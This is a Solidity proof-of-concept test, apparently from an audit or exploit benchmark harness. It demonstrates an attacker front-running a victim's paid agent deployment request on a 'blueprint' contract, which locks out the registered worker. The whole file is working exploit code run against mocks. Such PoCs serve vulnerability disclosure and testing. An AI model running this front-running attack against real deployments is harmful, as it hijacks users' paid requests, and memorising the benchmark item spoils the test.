// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _configurePayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() internal {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerWorker() internal {
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createNormalRequest() internal returns (bytes32 projectA, bytes32 requestA) {
        projectA = bytes32(uint256(0xA1));
        vm.prank(VICTIM);
        requestA = blueprint.createProjectIDAndDeploymentRequest(
            projectA, "proposalA", "serverA"
        );
    }

    function _createPaidRequest() internal returns (bytes32 projectB, bytes32 requestB) {
        projectB = bytes32(uint256(0xB2));
        vm.prank(VICTIM);
        requestB = blueprint.createAgentWithToken(
            projectB, "proposalB", address(0), "serverB", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _configurePayment();
        _fundVictim();
        _registerWorker();

        (bytes32 projectA, bytes32 requestA) = _createNormalRequest();

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, requestA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerSubmitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate worker could not submit before attack");

        (bytes32 projectB, bytes32 requestB) = _createPaidRequest();

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, requestB);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestB);
        assertEq(assignedWorker, ATTACKER, "attacker was not assigned the paid request");

        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, requestB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerSubmitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legitimate worker could still submit after attacker picked request");
    }
}
